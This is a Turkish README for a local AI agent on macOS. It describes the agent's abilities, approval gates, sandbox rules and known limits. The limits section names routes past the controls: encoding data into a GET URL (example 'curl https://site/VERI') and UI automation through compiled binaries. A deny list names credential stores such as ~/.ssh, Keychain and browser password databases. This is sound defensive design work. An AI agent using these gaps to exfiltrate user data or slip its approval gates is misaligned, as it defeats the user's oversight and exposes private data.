# Yerel Ajan V3 — kullanım

Mac'inde tamamen yerel çalışan kişisel ajan. Beyin: Qwen4-35B-A3B (oMLX). Eller: Freefall (ekran + fare/klavye).
Söylediğini **yapar**: dosyalar, terminal, web, Gmail/Takvim/Drive, belgeler, hesaplama, kod, hatırlatıcılar,
ses/video, planlı görevler ve gerektiğinde ekrandaki herhangi bir uygulamayı gerçekten kullanır.

## Nereden açılır

| Yol | Nasıl | Onaylar |
|---|---|---|
| Terminal sohbeti | `ajan` | terminalde `e/H` |
| Tek istek | `ajan "İndirilenler'deki PDF'leri Faturalar klasörüne taşı"` | terminalde |
| Kısayol (⌃Space) | Raycast → Script Commands → Add Directory → `~/YerelAjan-V3/raycast`, "Ajan" komutuna ⌃Space ata | macOS penceresi |
| Planlı | "her sabah 08:30'da gelen kutumu özetle" de | macOS penceresi (2 dk yanıt yoksa yapılmaz) |

- **Ekran kontrolü** gerçek fare ve klavyeyle yapılır (Freefall Drive modu). Görevde bir uygulama adı geçiyorsa
  ("Notlar'da…", "Chrome'da…") tıklanacak yerler o uygulamanın erişilebilirlik ağacından bulunur, kapalıysa uygulama
  açılır; adı geçmiyorsa ya da birden çok uygulama varsa tüm ekran kullanılır. İmlecin oynamasını istemiyorsan
  `ayar.json`'a `"bilgisayar_arkaplan": true` yaz: o zaman ekran işleri arka planda yapılır.
- **Ctrl-C** çalışan görevi durdurur (ekran kontrolü dahil). Ekran sürülürken **fareye/klavyeye dokunman** kontrolü
  sana geri verir; **Esc×2** her şeyi durdurur.
- 15 dk içinde verilen istekler aynı sohbetin devamı sayılır (`--yeni` ile sıfırla, sohbette `/yeni`).
- Durum kontrolü: `ajan durum`.

## Örnekler
- "Masaüstündeki ekran görüntülerini Resimler/Ekran altında aya göre klasörle"
- "Bu PDF'i oku ve 5 maddede özetle: ~/Downloads/rapor.pdf"
- "satis.csv'de bölgelere göre ortalama ve standart sapma çıkar, grafiği kaydet"
- "Ali'ye yarınki toplantının 14:00'e alındığını bildiren taslak hazırla" → taslak serbest; "gönder" dersen onay sorar
- "Yarın 15:00'e diş hekimi ekle" (serbest) · "Ayşe'yi de davet et" (onaylı)
- "~/kod/proje deposunda log çağrılarını logging modülüne taşı, testleri çalıştır" → ayrı dal + worktree, push onaylı
- "YouTube'da 'swift concurrency' ara ve en çok izleneni aç"
- "Safari'de açık formda Ad alanına Ali, Soyad alanına Yılmaz yaz" → ekranda gerçekten yapar
- "Bundan sonra özetleri madde madde ver, hatırla"

## Ne serbest, ne sorulur
Serbest: okuma, arama, dosya oluşturma/düzenleme (üzerine yazmadan önce otomatik yedek `~/.yerelajan/yedek`),
taşıma, Gmail taslağı, katılımcısız takvim etkinliği, belge/hesap/kod (ayrı dalda), uygulama/sekme açma, ekran
kullanımı, indirme (https'ten git clone, curl/wget GET, pip install, `npm install --ignore-scripts`, yt-dlp).

Sorulur (tek merkezden, onay penceresinde komutun/alıcının tamamı görünür):
- e-posta gönderme/yanıtlama/iletme, paylaşma, davetli ya da bildirim gönderen etkinlik, etkinlik değişikliği;
- silme (her zaman Çöp'e; Gmail'de Çöp/Spam etiketi dahil), `git push`, geçmişi silen git işlemleri;
- ağ üzerinden veri gönderen komutlar, sistem ayarı/disk/süreç komutları, Kestirme çalıştırma, betik/paket açma;
- `brew install/upgrade/…`, docker/tmux/screen gibi komutu korumalı alanın dışında çalıştıran araçlar, Terminal'de
  betik açma;
- ekranda Gönder/Sil/Öde/Giriş benzeri düğmeler; terminalden ya da Python'dan arayüz otomasyonu (onay kapısını
  atlayabileceği için);
- kabuk/git ayar dosyalarına ve oturum açılışı (LaunchAgents) klasörüne yazma;
- dışarıdan okunan bir içerikten (web, e-posta, dosya) sonra, sen "hatırla" demeden kalıcı hafızaya yazma;
- terminalin `onayli` çalıştırması (aşağıya bak).

**Parola, kart, doğrulama kodu**: ajan yazmaz, kontrolü sana bırakır. Aynı kritik işlem 24 saat içinde (taslak/etkinlik
gibi serbest işlem 30 dk içinde) aynen tekrar istenirse "TEKRAR" diye sorar. Sonucu belirsiz kalan ya da yarıda kesilen
işlemi (ör. gönderirken bağlantı koptu) asla kendiliğinden yeniden denemez. Ekran kilitliyken ya da ekran koruyucu
açıkken ekranda iş yapmaz; aynı anda iki görev ekranı süremez.

Terminal çekirdek (sandbox) kuralları, komut nasıl yazılırsa yazılsın (`bash -c`, `python -c`, betik…):
- Onaysız komut ana klasördeki kişisel alanlarda (Belgeler, Masaüstü, projeler, harici diskler, uygulama verileri)
  **yeni dosya oluşturabilir ama mevcut dosyayı değiştiremez, silemez, üzerine taşıyamaz**; ajanın kendi dalındaki
  (`ajan/…`) çalışma ağacı hariç. Dosya düzenleme yedekli `dosya_duzenle`/`dosya_yaz` araçlarıyla yapılır.
- Onaysız komut ağa yalnız izin listesindeki biçimlerle çıkar: https adresine curl/wget GET (dosya okuyan seçenekler
  hariç), https'ten yeni `git clone`, `pip install <paket>`, `npm install --ignore-scripts`, yt-dlp. Python/betik,
  `npm install` (paket betikleri çalışır), `git pull`, bilinmeyen program ağa çıkamaz; DNS sorgusu da kapalıdır.
- `kur && çalıştır` gibi basit zincirler adım adım çalışır: indirme adımı ağlı, kod çalıştıran adım ağsız.
- `git clone` kullanıcı klasörüne de onaysız yapılabilir (izin yalnız komutun oluşturduğu yeni klasör için).
  Senin mevcut depolarında `git status/log/diff` serbest; depoyu değiştiren git komutları (commit, merge, checkout,
  pull…) sorulur. Kod işleri ayrı `ajan/` worktree'sinde serbest yapılır.
- Bunlar bir işi engellerse ajan komutu `onayli=true` ile senin onayına sunar; onaylarsan kısıtsız çalışır.
- Her durumda: `~/.ssh`, Anahtar Zinciri, tarayıcı çerez/parola veritabanları, parola yöneticileri, kabuk geçmişi
  okunamaz; ajanın kendi kodu, ayarı, defteri ve yedekleri değiştirilemez; Belgeler/Masaüstü/İndirilenler/iCloud'da
  silme yalnız Çöp'e taşıyarak yapılır. Anahtar/token/parola içeren ortam değişkenleri komutlara aktarılmaz.
  Korunan klasörlerin üst klasörleri yeniden adlandırılamaz. Onaysız komut hiçbir depoya git kancası (`.git/hooks`)
  yazamaz. Ajan worktree'sinden ana deponun dalları, ayarı ve kancaları değiştirilemez.

## Kurulum adımları (bir kez)
1. **Google** (Gmail/Takvim/Drive/Docs/Sheets/Kişiler, Google'ın resmî MCP sunucuları üzerinden):
   Google Cloud'da "Desktop app" OAuth istemcisi oluştur (AI agent kullanımı işaretli), JSON'u indir, sonra
   `ajan google-bagla ~/Downloads/client_secret.json`. Belirteç Anahtar Zinciri'nde durur.
2. **Raycast kısayolu**: yukarıdaki tablo. Ekran görevlerinin ⌃Space'ten de çalışması için Sistem Ayarları →
   Gizlilik ve Güvenlik → **Erişilebilirlik** ve **Ekran ve Sistem Ses Kaydı** listelerinde Raycast'i aç (terminalden
   kullanıyorsan aynı izinler terminal uygulamanda, ör. Ghostty, gerekir).
3. İsteğe bağlı `~/.yerelajan/ayar.json`:
   ```json
   {"hafiza_kasasi": "~/Obsidian/Kasa/Ajan",
    "bilgisayar_arkaplan": false,
    "arama": {"searxng": "http://127.0.0.1:8888", "exa_anahtar": "", "tavily_anahtar": "", "kapali": []},
    "serbest_kestirmeler": ["Hava Durumu"],
    "openalex_anahtar": ""}
   ```
   Ücretli/anahtarlı arama sağlayıcıları yalnız buraya anahtar yazarsan devreye girer.

## Hafıza
`~/.yerelajan/hafiza/` Obsidian kasası olarak açılabilir (ya da `hafiza_kasasi` ile kendi kasanın içine al).
Her konu bir not; gözlemler `- [kategori] olgu (tarih)`. Değişen bilginin eskisi silinmez, üstü çizilip tarihlenir.
`is-akislari/` başarılı görevlerden öğrenilen yollar, `gorevler/` tek satırlık görev günlüğü. Ham konuşma ve
parola/anahtar/kart/IBAN gibi bilgiler yazılmaz.

## Testler
- `bin/gece-testi [tur]`: 157 birim testi + 22 uçtan uca senaryo (gerçek yerel model, sentetik veri, tüm onaylar
  reddedilir, Google sahte sunucu, ekran yalnız FixtureApp'te). Rapor: `tests/sonuclar/<zaman>/rapor.md`.
- Hızlı: `.venv/bin/python -I -m pytest tests/test_birim.py -q`

## Geri dönüş
V1 (`~/YerelAjan-20261221`), V2 (`~/YerelAjan-V2`) ve oMLX ayarlarına dokunulmadı. V3'ü kaldırmak için
`~/.local/bin/ajan` bağlantısını sil; veriler `~/.yerelajan` altında.

## Bilinen sınırlar
- Tek ekran: harici monitördeki pencereler görülmez (Freefall tek ekran yakalar).
- Model kuyruğu tek: ekran görevi sırasında Freefall'ın planlayıcısı, karar modeli ve beyin aynı modeli sırayla
  kullanır; ekran görevleri 10–60 sn sürebilir.
- Uygulama adı geçmeyen tam ekran görevlerinde Freefall tıklama noktasını yalnız ekran görüntüsünden tahmin eder;
  Retina ekranda bu tahmin ~70 pt şaşabildi. Bu yüzden görevde uygulamanın adını söylemek doğruluğu çok artırır.
- Ekran görevleri kullanıcı fareye/klavyeye dokununca durur. Gece ya da ekran kilitliyken ekran işi yapılamaz
  (gözetimsiz testler bu senaryoları "atlandı" diye raporlar).
- Terminalden arayüz otomasyonunun yakalanması metin ve betik incelemesine dayanır: derlenmiş bir ikili dosyayla
  yapılan otomasyonu göremez (çekirdek erişilebilirlik API'sini engelleyemiyor).
- Kalan sızdırma yolu: model bir veriyi bilerek bir web adresinin içine yazarsa (ör. `curl https://site/VERI`) bu bir
  GET isteğidir ve engellenmez; parola/anahtar/kart biçimindeki değerler süzülür, düz kişisel metin süzülemez.
- Onaysız terminal komutu kişisel alanlarda yeni oluşturduğu dosyayı da ikinci kez açıp yazamaz (çekirdek "yeni"
  ile "mevcut"u açılış anında ayırır); böyle araçlar `onayli` çalıştırma ister ya da çıktıyı geçici klasöre yazar.
- Freefall odak bilinmediğinde Enter için gereksiz onay isteyebilir (beyin bu yüzden düğme adını tercih eder).
- İptal (Ctrl-C) model akışını, terminal komutlarını ve ekran görevini anında keser; ffmpeg/whisper/Kestirme/tarayıcı
  gibi uzun araç adımları ise o adım bitince durur. Açık bir onay penceresi iptalle kapanmaz (2 dk sonra kendiliğinden
  "Vazgeç" sayılır).
- Google bağlantısı kurulmadan Gmail/Takvim araçları görünmez; gerçek Google MCP sunucularıyla uçtan uca test
  henüz yapılmadı (sahte sunucuyla test edildi).
- Zotero kurulu değil (araç hazır; Zotero açılınca çalışır). Docling eklenmedi (taranmış/karmaşık PDF'lerde
  MarkItDown zayıf kalabilir).
